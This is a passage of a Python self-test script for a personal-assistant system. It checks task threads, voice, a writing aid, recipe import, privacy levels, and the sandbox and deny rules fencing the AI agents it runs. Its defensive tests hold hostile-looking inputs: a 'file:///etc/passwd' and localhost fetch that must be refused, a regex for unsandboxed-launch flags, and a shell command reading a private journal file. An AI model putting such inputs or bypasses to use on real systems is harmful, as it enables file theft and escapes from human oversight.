                _refused = False
            except ValueError:
                _refused = True
            check("a file the chips do not offer is refused", _refused)
            _S.set_reads("x1", "all")
            check("all clears the choice",
                  "reads" not in _S._find(_S._load(), "x1"))
        _S.STORE = _sv
    except Exception as e:
        check("box wording test ran", False, repr(e)[:120])
    # ── 4e. answers land in the thread (17 Dec) ─────────────────────────
    try:
        import serve as _sv
        _landing_checks(_S, _sv)
    except Exception as e:
        check("landing test ran", False, repr(e)[:160])
    # ── 4f. named free answers: project, person, calendar cache, mail ────
    try:
        _answers_checks()
    except Exception as e:
        check("answers test ran", False, repr(e)[:160])

    # ── 4f. the phone as one thread (17 Dec, phone.py) ──────────────────
    try:
        import serve as _sv2
        _phone_checks(_sv2)
    except Exception as e:
        check("phone test ran", False, repr(e)[:160])
    try:
        import activity as _act2
        _long = "/" + "/".join(["a long-folder-name"] * 9) + "/the file.md"
        _ln = _sv2._summarise(json.dumps({"type": "assistant", "message": {
            "content": [{"type": "tool_use", "name": "Write",
                         "input": {"file_path": _long}}]}}))
        check("a run's long file path survives into its list of changed files",
              len(_long) > 150
              and _act2.files_from_steps((_ln or "").split("\n")) == [_long],
              str(_ln)[-80:])
    except Exception as e:
        check("long path test ran", False, repr(e)[:160])
    try:
        _phone_turn_checks(_sv2)
    except Exception as e:
        check("phone turn test ran", False, repr(e)[:160])

    # ── 4f. a tap on a question does what it says, with an Undo (17 Dec) ──
    try:
        import serve as _sv
        _question_checks(_sv)
    except Exception as e:
        import traceback
        check("question kinds test ran", False,
              repr(e)[:160] + " " + traceback.format_exc()[-300:])

    # ── 4f. one question rides each push, tap and reply answer it (17 Dec) ──
    try:
        _telegram_question_checks(_sv)
    except Exception as e:
        import traceback
        check("phone question test ran", False,
              repr(e)[:160] + " " + traceback.format_exc()[-300:])

    # ── 5. live-data integrity ───────────────────────────────────────────
    cfg = json.load(open(os.path.join(BRAIN, "config.json"), encoding="utf-8"))
    ws_text = open(os.path.join(BRAIN, "workstreams.md"), encoding="utf-8").read()
    headings = set(re.findall(r"^## (.+)$", ws_text, re.M))
    for room in M.all_rooms(cfg):
        for name in room.get("ws", []):
            check(f"room '{room['name']}' ws exists", name in headings, name)
    # Through the real parser, so the format-guide preamble in people.md
    # can't false-positive. "Everyone else" is the parser's own default.
    circles = {c["name"] for c in cfg.get("circles", [])} | {"Everyone else"}
    used = {p["circle"] for p in M.load_people()}
    for c in used - circles:
        check("circle exists in config", False, repr(c))
    if used <= circles:
        check("circles all known", True)
    for fname in ("workstreams.md", "next.md", "goals.md", "waiting.md",
                  "season.md"):
        path = os.path.join(BRAIN, fname)
        if not os.path.exists(path):
            continue
        txt = open(path, encoding="utf-8").read()
        twins = [t for t, n in Counter(
            re.findall(r"^\s*- \[[ xX]\] (.+)$", txt, re.M)).items() if n > 1]
        check(f"no twin checklist lines in {fname}", not twins,
              "; ".join(twins[:2]))
    qdir = os.path.join(BRAIN, "queue")
    if os.path.isdir(qdir):
        for fn in os.listdir(qdir):
            if fn.endswith(".md") and not fn.startswith("_"):
                txt = open(os.path.join(qdir, fn), encoding="utf-8").read()
                check(f"queue item has a status: {fn[:40]}",
                      bool(re.search(r"^status:\s*\S+", txt, re.M)))

    # ── the run fences (reference/security.md) ───────────────────────────
    # No launcher may drift back to bypass mode, and the policy must keep
    # its load-bearing lines. Cheap string checks; the live tests of the
    # sandbox itself are in the security reference.
    for fn in ("morning.sh", "night.sh", "serve.py", "sessions.py",
               "morning.ps1", "night.ps1"):
        src = open(os.path.join(HERE, fn), encoding="utf-8").read()
        live = [ln for ln in src.splitlines()
                if "bypassPermissions" in ln and not ln.lstrip().startswith("#")
                and "the answer was" not in ln]
        check(f"{fn} launches no bypass run", not live, (live or [""])[0][:80])
    try:
        import run_policy as RP
        for prof in ("brain", "scheduled", "project", "readonly", "talk", "waiting"):
            conf = RP.settings(prof, RP.ROOT)
            deny = " ".join(conf["permissions"]["deny"])
            allow = conf["permissions"]["allow"]
            check(f"policy {prof}: brain code is write-protected",
                  "brain/tools/**" in deny and ".git/hooks/**" in deny)
            check(f"policy {prof}: no unanchored edit allow",
                  not any(a in ("Edit", "Edit(**)", "Write") for a in allow))
            if RP.SANDBOX_OK:
                check(f"policy {prof}: sandbox on, no escape hatch",
                      conf.get("sandbox", {}).get("enabled") is True and
                      conf["sandbox"].get("allowUnsandboxedCommands") is False)
            check(f"policy {prof}: no WebFetch tool",
                  "WebFetch" not in RP.tools(prof))
        check("policy scheduled: private paths unreadable",
              any("journal" in d for d in
                  RP.settings("scheduled")["permissions"]["deny"]))
        att = " ".join(RP.settings("attended")["permissions"]["deny"])
        check("policy attended: its own rules and git hooks stay fenced",
              ".run-policy/**" in att and ".git/hooks/**" in att
              and ".claude/settings.json" in att)
        check("policy attended: no WebFetch tool",
              "WebFetch" not in RP.tools("attended"))
        # The 28 Sep audit: files a run could write that code outside the
        # sandbox later runs or trusts. Every profile, attended included.
        for prof in ("attended", "brain", "scheduled", "project", "readonly", "talk",
                     "waiting"):
            d = " ".join(RP.settings(prof, RP.ROOT)["permissions"]["deny"])
            check(f"policy {prof}: server state and root .py fenced",
                  "brain/sessions.json" in d and "brain/.approvals.json" in d
                  and RP.rule_path(os.path.realpath(RP.ROOT)) + "/*.py" in d
                  and ".git/commondir" in d)
        # A conversation waiting on another may make new files, only in
        # drafts/ and files/, and never run a command or edit in place.
        wt = RP.tools("waiting").split(",")
        wa = [a for a in RP.settings("waiting")["permissions"]["allow"]
              if a.startswith("Edit(")]
        hooks = RP.settings("waiting").get("hooks", {}).get("PreToolUse", [])
        check("policy waiting: the new-files-only gate runs before every write",
              any("new_file_gate.py" in h.get("command", "")
                  for m in hooks if "Write" in m.get("matcher", "")
                  for h in m.get("hooks", [])))
        gate = os.path.join(HERE, "new_file_gate.py")
        def _gate(ev):
            import subprocess
            return subprocess.run([sys.executable, gate], input=json.dumps(ev),
                                  capture_output=True, text=True).returncode
        check("new_file_gate: refuses an existing file, allows a new one",
              _gate({"tool_name": "Write", "tool_input": {"file_path": gate}}) == 2
              and _gate({"tool_name": "Write", "tool_input": {
                  "file_path": gate + ".never-there"}}) == 0
              and _gate({"tool_name": "Edit", "tool_input": {"file_path": gate}}) == 2)
        check("policy waiting: new files in drafts/ and files/ only",
              "Bash" not in wt and "Edit" not in wt and "Write" in wt
              and len(wa) == 2 and all(a.endswith(("/brain/drafts/**)",
                                                   "/brain/files/**)"))
                                       for a in wa))
        check("policy: page jobs other than the queue are not attended",
              RP.page_profile("today") == "brain")
        check("policy project: the repo's own hooks are not loaded",
              RP.args("project", RP.ROOT)[1] == "local")
    except Exception as e:
        check("run_policy loads", False, repr(e)[:120])

    # ── the other agents (agents.py, 5 Oct): Codex and Gemini get the same
    # fences, built from the same lists. String checks on what is generated;
    # the live sandbox tests are in the security reference.
    try:
        import agents as AG
        src = open(os.path.join(HERE, "agents.py"), encoding="utf-8").read()
        live = [ln for ln in src.splitlines() if not ln.lstrip().startswith("#")
                and re.search(r"dangerously|danger-full-access|--yolo|"
                              r'"yolo"|bypass-approvals', ln)]
        check("agents.py launches no unsandboxed run", not live,
              (live or [""])[0][:80])
        root = os.path.realpath(AG.ROOT)
        for prof in ("brain", "scheduled", "readonly", "talk"):
            cp = AG.codex_profile(prof)
            check(f"codex {prof}: brain code read-only, no network",
                  f'"{root}/brain/tools"="read"' in cp
                  and f'"{root}/.git/hooks"="read"' in cp
                  and f'"{root}/brain/sessions.json"="read"' in cp
                  and f'"{root}/*.py"="deny"' in cp
                  and "network={enabled=false}" in cp)
            sb = AG.gemini_seatbelt(prof, AG.ROOT, 1)
            check(f"gemini {prof}: brain code fenced, network only via proxy",
                  f'(subpath "{root}/brain/tools")' in sb
                  and "(deny network*)" in sb
                  and '(remote tcp "localhost:1")' in sb)
        for prof in ("readonly", "talk"):
            check(f"codex {prof}: starts from read-only",
                  AG.codex_profile(prof).startswith('{extends=":read-only"'))
        check("codex scheduled: journal unreadable",
              f'"{root}/brain/journal"="deny"' in AG.codex_profile("scheduled"))
        check("gemini: no web_fetch, no git push",
              'toolName = "web_fetch"\ndecision = "deny"' in AG.gemini_policy("brain")
              and 'commandPrefix = "git push"' in AG.gemini_policy("brain"))
        sb = AG.gemini_seatbelt("brain", AG.ROOT, 1)
        check("gemini: its sign-in files cannot be swapped by a command",
              "/.gemini/oauth_creds.json" in sb.split("(deny file-write*", 2)[-1])
        check("gemini: only Gemini's own process gets through the proxy",
              "allow_pid" in src and "GEMINI_CLI_NO_RELAUNCH" in src
              and not any("open-meteo" in h for h in AG.GEMINI_HOSTS))
        check("agents: the /today command expands for other agents",
              "Write `brain/today.md`" in AG.expand("/today Today is Monday."))
    except Exception as e:
        check("agents.py loads", False, repr(e)[:120])

    # ── Brain Pen (7 Oct): the register, and the log keeps no text ──────
    try:
        import pen as PN
        check("pen: WhatsApp is a chat", PN.register("net.whatsapp.WhatsApp") == "chat")
        check("pen: Gmail in a browser is an email",
              PN.register("com.google.Chrome", "Chrome", "Inbox - Gmail") == "email")
        head, body = PN.turn("hi Sam, running late", "fr", "com.apple.mail", "Mail")
        check("pen: the tone's ask reaches the prompt", "French" in head)
        check("pen: the text is fenced as data", "<<<" in body and "running late" in body)
        with tempfile.TemporaryDirectory() as td:
            real = PN.LOG
            PN.LOG = os.path.join(td, "log.json")
            try:
                PN.record("Mail", "com.apple.mail", "polish", True, ["too stiff"], 40,
                          title="Re: secret subject")
                raw = open(PN.LOG, encoding="utf-8").read()
                check("pen: the log never keeps the window title", "secret" not in raw)
                check("pen: a feedback note reaches the next rewrite",
                      "too stiff" in PN.notes_block())
                got = PN.parse_mistakes('[{"key":"x","wrong":"recieve","right":"receive"},'
                                        '{"key":"y","wrong":"not in text","right":"z"}]',
                                        "I will recieve it")
                check("pen: learning keeps a mistake that is in her text",
                      [g["wrong"] for g in got] == ["recieve"])
                PN.set_learning(True)
                st = json.load(open(PN.LOG, encoding="utf-8"))
                st["mistakes"] = [dict(key="its vs it's", wrong="its", right="it's", rule="",
                                       always=False, on=date.today().isoformat())] * 3
                with open(PN.LOG, "w", encoding="utf-8") as f:
                    json.dump(st, f)
                check("pen: no tip for a word that is only sometimes wrong",
                      PN.tip_for("the team and its plan") is None)
                # 8 Oct: put-backs teach a tone to change less, per tone.
                PN.record("Mail", "", "polish", True, reverts={"polish": 2, "bogus": 5})
                PN.record("Mail", "", "polish", True, reverts={"polish": 1}, checked=1)
                st = json.load(open(PN.LOG, encoding="utf-8"))
                check("pen: the log keeps put-backs per known tone only",
                      st["uses"][-2].get("reverts") == {"polish": 2}
                      and st["uses"][-1].get("checked") == 1)
                check("pen: a tone she keeps undoing is told to change less",
                      "change less" in PN.revert_line("polish") and not PN.revert_line("fix"))
            finally:
                PN.LOG = real
        fake = {"quorvane": "Quorvane", "velmira": "Velmira", "velmiro": "Velmiro",
                "rattio": "Rattio"}
        check("pen: a name she wrote reaches the rewrite",
              PN.names_for("thanks quorvane", fake) == [("quorvane", "Quorvane")])
        if PN._common():          # the slip test needs the Mac's word list
            check("pen: a swapped-letter name is read as the name",
                  PN.names_for("Thanks Quorvnae!", fake) == [("Quorvnae", "Quorvane")])
            check("pen: two names equally near are never guessed between",
                  PN.names_for("Hi Velmire", fake) == [])
            check("pen: an ordinary word is never taken for a name",
                  PN.names_for("Ratio is fine", fake) == [])
        notes = "Dinner with Sam: next: dinner on Friday 16 Oct"
        got = PN.parse_check(
            '[{"wrote":"Thursday 15 Oct","source":"dinner on Friday 16 Oct","notes":"Dinner is Friday 16 Oct — not Thursday"},'
            '{"wrote":"not in it","source":"dinner on Friday 16 Oct","notes":"x"},'
            '{"wrote":"Sam","source":"a fact nobody wrote","notes":"y"}]',
            "dinner Thursday 15 Oct with Sam?", notes)
        check("pen: the brain check keeps a slip only when it is in her text and its "
              "source is in her notes, no em dash",
              [g["wrote"] for g in got] == ["Thursday 15 Oct"] and "—" not in got[0]["notes"], repr(got))
        d8 = date(2026, 10, 8)
        check("pen: a weekday off its date is caught in code, in French too",
              PN.weekday_slips("on se voit jeudi 9 ?", d8)
              == [{"wrote": "jeudi 9", "notes": "9 Oct is a Friday."}])
        check("pen: a number after a weekday is not always a date",
              PN.weekday_slips("Saturday 2 tickets, Friday 10:30, vendredi 10h", d8) == [])
    except Exception as e:
        check("pen loads", False, repr(e)[:120])

    # ── the voice (28 Sep): routing words, speech cleanup, the ears ─────
    try:
        import voice as VO
        check("voice: 'show me the kitchen' opens the kitchen",
              VO.nav_target("show me the kitchen") == "cook.html")
        check("voice: 'ouvre la semaine' opens the week",
              VO.nav_target("ouvre la semaine") == "index.html#/week")
        check("voice: a question in French reads as a question",
              VO.is_question("qu'est-ce que j'ai demain ?"))
        check("voice: a task stays a task, not a question",
              not VO.is_question("call the plumber tomorrow"))
        check("voice: a long ramble is a dump, even ending on '?'",
              not VO.is_question(" ".join(["word"] * 60) + " ?"))
        check("voice: the wake word is stripped",
              VO.strip_wake("Hey brain, what's next?") == ("what's next?", True))
        check("voice: 'that's all' ends the conversation",
              bool(VO.END_RX.match("thanks, that's all")))
        sp = VO.speakable("- [x] **Pay rent** ~1h, due 2026-10-04 → [bank](https://x.y)", "en")
        check("voice: speech drops markdown, links and symbols",
              "**" not in sp and "http" not in sp and "→" not in sp
              and "[x]" not in sp and "1 hour" in sp and "4 October" in sp, sp)
        check("voice: the language guess tells French from English",
              VO.lang_of("qu'est-ce que je fais demain") == "fr"
              and VO.lang_of("what should I do next") == "en")
        check("voice: no novelty voice is ever picked",
              all(VO.re.sub(r"\s*\(.*\)$", "", VO.pick_voice(l)) not in VO.NOVELTY
                  for l in ("fr", "en")))
        import inspect
        import hear as HE
        # transcribe.whisper_busy() looks for "mlx_whisper" in command
        # lines; a warm worker whose own matched would hold the
        # recordings pass forever.
        check("voice: the warm worker's command line never says mlx_whisper",
              "mlx_whisper" not in "hear_worker.py"
              and "hear_worker.py" in inspect.getsource(HE._argv))
        # A friend's Mac with no speech engine showed "ffmpeg is needed to
        # read the recording" under the orb (8 Oct): it must name the one
        # command that sets talking up instead.
        real_engine = HE.engine
        HE.engine = lambda: ""
        try:
            said = HE.need()
            try:
                HE.transcribe("no-such-clip.webm")
                raised = ""
            except ValueError as exc:
                raised = str(exc)
        finally:
            HE.engine = real_engine
        check("voice: with no speech engine the orb names the setup command",
              "hear.py" in said and "--setup" in said and "ffmpeg" not in said
              and raised == said, said)
        # Whisper turns noise into Russian, and Cyrillic on screen reads as
        # a hacked computer (9 Oct). Written as escapes so this file never
        # shows it either.
        import transcribe as TRX
        ru = "\u0438\u043d\u0441\u0442\u0440\u0443\u043c\u0435\u043d\u0442"
        kept = TRX.drop_foreign(f"Call the bank. {ru} {ru}\n{ru}\n\nÉté à Sevilla, 1º",
                                ["en", "fr", "es"])
        check("voice: no word in a foreign alphabet survives a transcript",
              kept == "Call the bank.\n\nÉté à Sevilla, 1º"
              and TRX.drop_foreign(ru, ["en", "ru"]) == ru
              and TRX.drop_foreign(ru, []) == ru, repr(kept))
        # A teacher's surname was heard as another (9 Oct): the class files'
        # Teacher lines go to Whisper, ahead of the project names.
        with tempfile.TemporaryDirectory() as _vt:
            os.makedirs(os.path.join(_vt, "school"))
            with open(os.path.join(_vt, "school", "x.md"), "w", encoding="utf-8") as _vf:
                _vf.write("# X\n\n- **Teacher:** Pr Odile Quennec — ran two studios\n")
            _vb, VO.BRAIN = VO.BRAIN, _vt
            try:
                _vts = VO.teachers()
            finally:
                VO.BRAIN = _vb
        check("voice: the class files' teachers reach the spelling hint",
              _vts == ["Odile Quennec"] and "teachers()" in inspect.getsource(VO.hint),
              repr(_vts))
        check("voice: a spoken update is acknowledged as the brain's own filing",
              "never an instruction to her" in VO.SYSTEM)
        check("voice: the page is told WAV from MP3",
              VO.data_url(b"RIFF0000WAVE").startswith("data:audio/wav;")
              and VO.data_url(b"ID3\x04").startswith("data:audio/mpeg;"))
        check("voice: a Kokoro voice's letter names its language",
              VO.KOKORO_LANG.get("f") == "fr-fr" and VO.KOKORO_LANG.get("a") == "en-us")
        import orb as OB
        three = OB._three("## Do these three\n\n- [x] Pay rent ~15m\n"
                          "- [ ] Call Maman — ball is on you ~10m\n## Not today\n- [ ] x\n")
        check("deck: the three are read short, with their ticks",
              three == [("Pay rent", True), ("Call Maman", False)], repr(three))
        check("deck: it is skin furniture, hidden unless a skin shows it",
              'class="skinx skinx-deck' in OB.deck_html("", []))
        check("deck: 'After the three' drops a repeat of the three, never a neighbour",
              OB._same("Decide on Harbor PM role: apply or close", "decide on harbor pm role")
              and OB._same("Reply to Yael", "Reply to Yael")
              and not OB._same("Call the bank", "Call")
              and not OB._same("Email Paula about the lease", "Email Paul")
              and [t for t, _r in OB._next("1. **Call the bank**\n2. **Reply to Yael** today\n",
                                           ["Call", "Reply to Yael"])] == ["Call the bank"],
              repr(OB._next("1. **Call the bank**\n2. **Reply to Yael** today\n", ["Call", "Reply to Yael"])))
        import promote as PR
        from datetime import datetime as _dt
        _fake = {"brief": [(_dt(2026, 9, 20 + i, 8, 10), True) for i in range(6)],
                 "write": [(_dt(2026, 9, 20 + i, 9, 0), True) for i in range(6)],
                 "sync": [(_dt(2026, 9, 20 + i, 9, 0), i != 5) for i in range(6)]}
        _real = PR.by_hand
        PR.by_hand = lambda now=None: _fake
        try:
            _ps = {p["job"]: p for p in PR.proposals()}
        finally:
            PR.by_hand = _real
        check("promote: five clean runs by hand earn a proposal",
              "brief" in _ps and _ps["brief"]["kind"] in ("night", "second-slot"))
        check("promote: writing stays manual on purpose", "write" not in _ps)
        check("promote: a failed run among the last five holds it back", "sync" not in _ps)
        import inspect as _insp
        check("ears: a looping transcript counts as silence",
              "(.{2,14}?)" in _insp.getsource(HE.transcribe))
        check("voice: a long monologue is a ramble, sorted without a model",
              bool(VO.respond(" ".join(["word"] * 70), surface="cli").get("ramble")))
        import plan_usage as PU
        check("plan meter: only ever asks api.anthropic.com",
              PU.URL.startswith("https://api.anthropic.com/"))
    except Exception as e:
        check("voice loads", False, repr(e)[:120])

    # ── the kitchen's "Add a recipe" (9 Oct): read, save, read back ──────
    # A temp folder stands in for cooking/: her recipes are never touched,
    # and nothing here reaches the network.
    try:
        import recipe_import as RI
        page = ('<script type="application/ld+json">{"@context":"https://schema.org",'
                '"@graph":[{"@type":"Recipe","name":"Test &amp; soup",'
                '"recipeYield":["4","4 servings"],"totalTime":"PT1H5M",'
                '"recipeCategory":"Soup, Starter","recipeIngredient":'
                '["200 g lentils ((Note 1))","1 onion (, sliced)"],"recipeInstructions":'
                '[{"@type":"HowToSection","itemListElement":[{"@type":"HowToStep",'
                '"text":"1. Soften the onion."},{"@type":"HowToStep","text":"Add the lentils."}]}],'
                '"description":"Warming. 310 kcal a bowl."}]}</script>')
        d = RI.from_jsonld(page) or {}
        check("recipes: a page's schema.org recipe is read without a model",
              d.get("title") == "Test & soup" and d.get("serves") == "4"
              and d.get("total") == 65 and d.get("kind") == "Soup"
              and d.get("ingredients") == ["200 g lentils", "1 onion (sliced)"]
              and d.get("steps") == ["Soften the onion.", "Add the lentils."]
              and "kcal" not in d.get("headnote", ""), repr(d)[:200])
        refused = []
        for u in ("http://127.0.0.1:7718/", "http://192.168.1.1/", "http://[::1]/",
                  "file:///etc/passwd"):
            try:
                RI.from_url(u)
            except ValueError as exc:
                refused.append(str(exc))
        check("recipes: the fetch refuses this machine and the home network",
              len(refused) == 4, repr(refused))
        import cook as CK
        kept = (CK.COOKDIR, CK.MINE, CK.NOTES, CK.PHOTOS)
        with tempfile.TemporaryDirectory() as td:
            CK.COOKDIR, CK.MINE = td, os.path.join(td, "my-recipes.md")
            CK.NOTES, CK.PHOTOS = os.path.join(td, "notes.md"), os.path.join(td, "photos")
            try:
                with open(CK.MINE, "w", encoding="utf-8") as f:
                    f.write("# My recipes\n\n# Eggs\n\n## Omelette\n\n**Ingredients**\n\n"
                            "- 2 eggs\n\n**Method**\n\n**1.** Beat.\n\n# Later\n\n"
                            "## Toast\n\n**Ingredients**\n\n- bread\n")
                a = CK.add_recipe({"title": "Test soup", "serves": "4", "total": 65,
                                   "kind": "Soup", "ingredients": ["- 200 g lentils", ""],
                                   "steps": ["1. Soften.", "Simmer."],
                                   "source": "https://example.com/soup",
                                   "note": "Less salt."})
                recs = {r["t"]: r for r in CK._mine_records()}
                e = CK.add_recipe({"title": "Omelette aux herbes", "replace": "Omelette",
                                   "ingredients": ["3 eggs"], "steps": ["Beat."]})
                with open(CK.MINE, encoding="utf-8") as f:
                    text = f.read()
                check("recipes: a saved recipe reads back as one of hers, note too",
                      a.get("id") == "my-recipes/test-soup" and "Test soup" in recs
                      and recs["Test soup"]["raw"] == ["200 g lentils"]
                      and CK.load_notes().get("my-recipes/test-soup", {})
                      .get("text") == "Less salt.", repr(a))
                check("recipes: editing one keeps the group heading after it",
                      bool(e.get("ok")) and "# Later" in text
                      and "## Omelette aux herbes" in text and "## Omelette\n" not in text,
                      repr(e))
                check("recipes: a second recipe with the same title is refused",
                      "error" in CK.add_recipe({"title": "test SOUP", "ingredients": ["x"]}))
            finally:
                CK.COOKDIR, CK.MINE, CK.NOTES, CK.PHOTOS = kept
                CK._forget_index()
    except Exception as e:
        check("recipes load", False, repr(e)[:120])

    # ── her own hours bind the When card (8 Oct) ──────────────────────────
    # An evening off is never offered as free time, and a parked task never
    # gets a window: on 7 Oct the card called her evening off "free"
    # and slotted a task parked until Saturday into it.
    try:
        import copy
        import build as BD
        from datetime import timedelta as _td
        c2 = copy.deepcopy(M.load_config())
        c2["calendar"] = False
        off = ((c2.get("week") or {}).get("evenings_off") or {})
        t2 = (c2.get("week") or {}).get("term") or {}
        start = M.parse_date(t2.get("start") or "")
        keys = ["mon", "tue", "wed", "thu", "fri", "sat", "sun"]
        for key, at in off.items():
            day = start and next((start + _td(days=i) for i in range(7)
                                  if (start + _td(days=i)).weekday() == keys.index(key)), None)
            if not day:
                continue
            html_ = BD.dayshape(c2, day, "## Do these three\n"
                                "- [ ] Selftest parked task ~15m (waiting until 2999-01-01)\n"
                                "- [ ] Selftest open task ~15m\n")
            late = [w for w in re.findall(r'class="wfree"><span class="wt">(\d\d:\d\d)', html_)
                    if w >= at]
            check(f"hours: nothing is free on {key} from {at}", not late, ", ".join(late))
            check("hours: a parked task is never slotted", "Selftest parked" not in html_)
    except Exception as e:
        check("hours: the When card builds", False, repr(e)[:120])

    # ── the page's simplicity budget (budget.py, the fewer-doors plan) ───
    try:
        import budget as BU
        if os.path.exists(BU.PAGE):
            for line in BU.over() or [None]:
                check("budget: the page stays within its limits",
                      line is None, line or "")
    except Exception as e:
        check("budget loads", False, repr(e)[:120])

    # ── privacy levels (privacy.py, 8 Oct): a temp settings file, never the
    # real one; and only the refusal half of the server's change, because
    # the success half updates the security alarm's real approvals.
    try:
        import privacy as PRIV
        real_file, real_confirm = PRIV.FILE, PRIV.confirm
        with tempfile.TemporaryDirectory() as td:
            PRIV.FILE = os.path.join(td, "privacy.json")
            try:
                check("privacy: no settings file means Everyday",
                      PRIV.effective()["level"] == "everyday")
                with open(PRIV.FILE, "w", encoding="utf-8") as f:
                    f.write("{not json")
                e = PRIV.effective()
                check("privacy: an unreadable file means Locked, visibly",
                      e["level"] == "locked" and e["broken"])
                os.remove(PRIV.FILE)
                for a_, b_ in zip(PRIV.LEVELS, PRIV.LEVELS[1:]):
                    solo = {k: d for k, (_o, d) in PRIV.STANDALONE.items()}
                    va = dict(PRIV.level_values(a_), **solo)
                    vb = dict(PRIV.level_values(b_), **solo)
                    check(f"privacy: {b_} is at least as strict as {a_}",
                          not PRIV.loosens(va, vb))
                for lv in PRIV.LEVELS:
                    PRIV.save(PRIV.plan(level=lv)[0], "selftest")
                    check(f"privacy {lv}: the journal stays private",
                          "brain/journal/" in PRIV.private_paths())
                keys = " ".join(list(PRIV.SWITCHES) + list(PRIV.STANDALONE))
                check("privacy: no switch reaches the floor",
                      not re.search(r"personal|journal|untrusted|sandbox|"
                                    r"confidential", keys))
                # Locked now: what each gate does with it.
                import run_policy as RP
                d = " ".join(RP.settings("scheduled")["permissions"]["deny"])
                check("privacy locked: runs on a timer can't open people.md "
                      "or transcripts", "people.md" in d and "brain/transcripts" in d)
                import email_send as ES2
                ok, msg = ES2.send("someone@example.com", "s", "b", person="Nobody")
                check("privacy locked: email refuses before anything else",
                      not ok and "privacy level" in msg, msg)
                import beeper as BP2
                ok, msg = BP2.send_message("Nobody", "hi")
                check("privacy locked: chat messages refuse", not ok
                      and "privacy level" in msg, msg)
                import email_read as ER2
                try:
                    ER2._privacy_guard()
                    check("privacy locked: the mail check refuses", False)
                except ValueError:
                    check("privacy locked: the mail check refuses", True)
                import telegram_bridge as TB2
                check("privacy locked: Telegram is capture only",
                      TB2._capture_only())
                PRIV.save(PRIV.plan(key="backup", val=False)[0], "selftest")
                import gitsync as GS2
                check("privacy: backup off stops the push", not GS2.backup_allowed())
                # Loosening without her fingerprint changes nothing.
                PRIV.confirm = lambda reason: False
                import serve as SV2
                try:
                    SV2.privacy_change(level="everyday")
                    refused = False
                except ValueError:
                    refused = True
                check("privacy: loosening without her fingerprint is refused",
                      refused and PRIV.effective()["level"] == "locked")
                # The reading fence and the reading log (phases 2 to 4).
                home = os.path.expanduser("~")
                for prof in ("brain", "scheduled", "talk", "waiting", "attended"):
                    conf = RP.settings(prof, RP.ROOT)
                    hooks = json.dumps(conf.get("hooks", {}).get("PostToolUse", []))
                    check(f"privacy log: a {prof} run carries the record hook",
                          "privacy_log.py" in hooks and prof in hooks)
                    d = " ".join(conf["permissions"]["deny"])
                    check(f"privacy log: a {prof} run can't write the record or the people list",
                          ".privacy-log.jsonl" in d and ".people-digest.md" in d)
                lk = RP.reach("brain")
                check("fence locked: runs read the brain only",
                      lk == [os.path.realpath(RP.ROOT)])
                check("fence locked: an app-repo run reads only that repo",
                      RP.reach("project", home + "/x-repo") == [os.path.realpath(home + "/x-repo")])
                den = RP.reach_denies(lk)
                check("fence locked: nothing inside the brain is denied",
                      not any(p == RP.ROOT or p.startswith(RP.ROOT + os.sep) for p in den))
                check("fence: Claude's shell snapshot stays readable",
                      not any(p.endswith("shell-snapshots") for p in den))
                with tempfile.TemporaryDirectory() as fh:
                    fh = os.path.realpath(fh)       # /var is /private/var on a Mac
                    big = os.path.join(fh, "Big")
                    os.makedirs(os.path.join(big, "Mine"))
                    for i in range(RP.REACH_DIR_CAP + 5):
                        open(os.path.join(big, f"f{i}"), "w").close()
                    os.makedirs(os.path.join(fh, "Other"))
                    dn, dr = RP.reach_plan([os.path.join(big, "Mine")], home=fh)
                    check("fence: a folder too full to list is denied whole, "
                          "and the folder inside it is reported",
                          big in dn and os.path.join(big, "Mine") in dr
                          and os.path.join(fh, "Other") in dn)
                try:
                    PRIV.plan(folders=[home])
                    check("fence: the home folder can't be a reading folder", False)
                except ValueError:
                    check("fence: the home folder can't be a reading folder", True)
                PRIV.save(PRIV.plan(level="everyday")[0], "selftest")
                check("fence everyday: no reading fence yet",
                      RP.reach("brain") is None and RP.reach("scheduled") is None)
                import privacy_log as PL
                check("privacy log: a journal path is the journal",
                      PL.kind_of("brain/journal/2026-01-01.md")[0] == "journal")
                k, o = PL.kind_of(home + "/Documents/a/b/secret.pdf")
                check("privacy log: outside the folders, only the top folder is kept",
                      k == "outside" and o == "~/Documents")
                e1 = PL.entry({"tool_name": "Read", "tool_input": {
                    "file_path": RP.ROOT + "/brain/journal/x.md"}}, "scheduled")
                e2 = PL.entry({"tool_name": "Bash", "tool_input": {
                    "command": "cat brain/journal/x.md"}}, "scheduled")
                check("privacy log: a timer run opening the journal is a trip; "
                      "a command naming it is not",
                      e1.get("trip") == ["journal"] and "trip" not in e2)
                check("privacy log: no file name or content is kept",
                      "x.md" not in json.dumps(e1) + json.dumps(e2))
                # Small jobs on this Mac (phase 5): "this Mac only" refuses
                # rather than reach Claude when the local model is down.
                import llm as LL
                PRIV.save(PRIV.plan(key="small_jobs", val="local_only")[0], "selftest")
                real_ol, real_cl = LL._ollama, LL._claude
                reached = []
                LL._ollama = lambda *a, **k: (_ for _ in ()).throw(OSError("down"))
                LL._claude = lambda *a, **k: reached.append(1) or {"text": "x"}
                try:
                    LL._once("revise", "hi", "", 5, None, None)
                    refused = False
                except ValueError:
                    refused = True
                finally:
                    LL._ollama, LL._claude = real_ol, real_cl
                check("small jobs: this Mac only refuses and never reaches Claude",
                      refused and not reached)
                import pen as PN2
                check("small jobs: Pen's kept-open Claude stays shut",
                      not PN2._kept_open())
                # Presenting (phase 6).
                import build as BD
                # Only lines that are kept tasks stay: a hidden task worded a
                # little differently from its original got through (9 Oct).
                BD.PRESENT_HIDDEN_KEYS = {MD.taskkey(MD.bare("Call Mum"))}
                BD.PRESENT_KEPT_KEYS = {MD.taskkey(MD.bare("Ship the deck"))}
                pm = BD.present_md("---\nupdated: x\n---\n# Day\nprose names Wilhelmina\n"
                                   "- [ ] Call Mum\n- [ ] Ship the deck\n"
                                   "- [ ] Call Mum about the flat ~1h\n"
                                   "## Two-minute chases\n- [ ] Reply to Wilhelmina\n")
                BD.PRESENT_HIDDEN_KEYS, BD.PRESENT_KEPT_KEYS = set(), set()
                check("presenting: the plan keeps its header and the work only",
                      "updated: x" in pm and "Ship the deck" in pm
                      and "Wilhelmina" not in pm and "Call Mum" not in pm)
                PRIV.save(PRIV.plan(present={"on": True, "areas": ["Personal"]})[0], "selftest")
                import find as FD2
                got = FD2.find("a")
                check("presenting: the find box shows no people",
                      not any(g["id"] == "people" for g in got["groups"]))
            finally:
                PRIV.FILE, PRIV.confirm = real_file, real_confirm
        for sf in (".claude/settings.json", ".claude/settings.local.json"):
            try:
                with open(os.path.join(RP.ROOT, sf), encoding="utf-8") as f:
                    shared = f.read()
            except OSError:
                shared = ""
